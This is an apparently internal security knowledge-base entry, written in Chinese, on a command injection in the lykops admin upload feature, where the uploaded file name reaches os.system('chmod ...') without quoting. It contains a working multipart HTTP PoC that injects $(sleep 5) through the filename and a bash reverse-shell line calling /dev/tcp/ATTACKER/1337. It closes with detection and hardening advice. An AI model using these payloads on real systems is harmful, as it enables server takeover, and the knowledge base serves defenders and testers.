---
id: web-generic-command-injection-upload-filename-chmod-os-system
title: lykops 后台上传文件名命令注入：upload_file 以 file.name 拼落盘路径，随后 os.system('chmod ...' + this_path) 未加引号执行
type: scenario
domain: web
path: web/generic
technique: upload-filename-chmod-os-system-command-injection
tags:
- python
- django
- file-upload
- filename-injection
- command-injection
- os-system
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V941
  verified_at: '2026-11-18T02:03:02+08:00'
  notes: 已对照原文与图 20-25 核对：upload_file（file.py 行 248）第 267 行 filename=random_str(10)+'_'+file.name、第 280 行 this_path=upload_dir+filename，第 289 行 os.system('chmod '+str(chmods)+' '+this_path)、第 394 行 os.popen('file --mime-type '+this_path+' | gawk ...') 均未转义，与卡中逐字一致；import_file（ansible/yaml.py 第 49 行 _is_login、第 73-79 行 try/except 两处 import_upload）与「上传出错执行两遍」一致（原文文字写『import_file 两次』，代码实为 import_upload 两次，卡按代码描述正确）；图 25 显示 filename=test.txt $(sleep 5) 响应延时约 10s，与两遍执行吻合。dedup_review 成立：既有 web-generic-command-injection-upload-filename-os-system 为 splitext 部分可控 + 下游 doctool 接口二次请求 os.system，本卡为同一 upload_file 内 chmod/os.popen 直接拼接、文件名完全可控、无需下游请求，非同链。未验证点：卡中『利用后清理 /file/upload/』为运维建议，原文未提；触发条件中的『鉴权可绕过』为补充可能性，原文仅用弱口令进后台。
url: /docs/web/generic/web-generic-command-injection-upload-filename-chmod-os-system/
draft: false
kb_aliases:
- 上传文件名 chmod 命令注入
- lykops ansible yaml import RCE
- os.system 拼接 this_path
- 文件名 $(sleep 5) 注入
- 上传文件名 RCE
---

## 一句话结论

lykops 后台的 ansible YAML 导入接口把上传文件的原始文件名拼进落盘路径，随后在 `upload_file` 内直接 `os.system('chmod ' + chmods + ' ' + this_path)`（以及 `os.popen('file --mime-type ' + this_path + ...)`）执行，路径未加引号，文件名中的 `$(...)`、`;`、反引号等 shell 元字符被解释，可注入任意命令；异常路径上导入函数被调用两次，命令会执行两遍。

## 原理

- 入口：路由 `^ansible/yaml/import$` → `import_file`（先 `_is_login` 校验后台登录）→ 表单文件 `request.FILES['file']` → `Manager_Yaml.import_upload(file, ...)` → `upload_file(file)`。
- 落盘名：`upload_file(file, upload_dir='', filename='', ...)` 中若未显式传 filename，则 `filename = random_str(10) + '_' + file.name`，`file.name` 来自 multipart 的 `filename` 字段，完全由攻击者控制；随后 `this_path = upload_dir + filename`。
- 命令拼接：函数内 `os.system('chmod ' + str(chmods) + ' ' + this_path)` 与 `os.popen('file --mime-type ' + this_path + ' | gawk ...')` 都未对 `this_path` 做 shell 转义或加引号，`os.system` 经 `/bin/sh -c` 执行，文件名中的命令替换 `$(...)`/反引号会在 sh 解析时执行。
- 两次执行：`import_file` 的 try/except 结构在上传处理抛异常时会在 except 分支再次调用 `import_upload`，因此同一文件名中的命令被执行两次（原文用 `$(sleep 5)` 观察到约 10 秒延迟）。
- 由于 filename 前缀有随机串，注入语法需保持文件名可创建（`$(...)`、`;` 等在 Linux 文件名中合法）；`/` 不可用。

## 触发条件

- 目标部署 lykops（或复用相同 `upload_file` 实现的应用），存在需要后台登录的文件导入/上传功能。
- 攻击者拥有后台账号（原文通过弱口令进入后台），或上传接口鉴权可绕过。
- 目标为 Linux/Unix（`/bin/sh`、`chmod`、`gawk`），文件名可控且包含 shell 元字符。

## 利用步骤

1. 登录后台，打开 ansible → 导入 YAML 页面（`/ansible/yaml/import`）。
2. 抓取 multipart 上传请求，把文件部分的 `filename` 改为带命令替换的名字，如 `test.txt $(sleep 5)` 验证延时，`test.txt $(id > /tmp/x)` 或反弹 shell 验证执行。
3. 提交后观察响应延迟/回连；注意导入失败路径会再执行一次，命令会执行两遍，构造幂等命令或反向 shell 自动重连。
4. 利用后清理 `/file/upload/` 下残留的伪造文件。

## PoC

```http
POST /ansible/yaml/import HTTP/1.1
Host: target:8000
Cookie: sessionid=<admin session>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="csrfmiddlewaretoken"

<token>
------X
Content-Disposition: form-data; name="name"

test
------X
Content-Disposition: form-data; name="file"; filename="test.txt $(sleep 5)"
Content-Type: image/jpeg

test
------X
Content-Disposition: form-data; name="describe"

test
------X--
```

响应约 10 秒后返回（命令执行两遍）；将 `$(sleep 5)` 换成 `$(bash -c 'bash -i >& /dev/tcp/ATTACKER/1337 0>&1')` 可获 shell。

## 变体与关联

- 同类模式见 [[web-generic-command-injection-upload-filename-os-system]]：文件名部分可控 + 下游接口把路径拼进 `os.system` + `${IFS}` 处理空格；本卡是同一上传函数内 `chmod/os.popen` 直接拼接、文件名完全可控，无需下游二次请求。
- 其它拼接点：`file --mime-type` 的 `os.popen`、初始化时对路径的 `chmod`；凡是用 `os.system`/`os.popen`/`subprocess(shell=True)` 拼文件路径的地方均可复现。
- 加固变体：若系统改用 `subprocess.run([...])` 列表参数并加引号，则文件名元字符失效，但路径穿越仍需单独校验。

## 检测与防御

- 修复：拼接 shell 命令前对路径加引号并转义（`shlex.quote`），或改用参数列表形式调用 `subprocess`；文件名使用服务端随机名，不使用用户原始文件名。
- 加固：上传目录最小权限；后台强制强口令与 MFA，限制上传接口访问来源。
- 检测：上传请求 filename 中出现 `$(`、`` ` ``、`;`、`|`、`&&` 等元字符；Web 进程派生 shell 执行 `chmod`/`file` 且参数含异常文件名；上传目录出现带命令语法的文件；响应时间异常延迟。
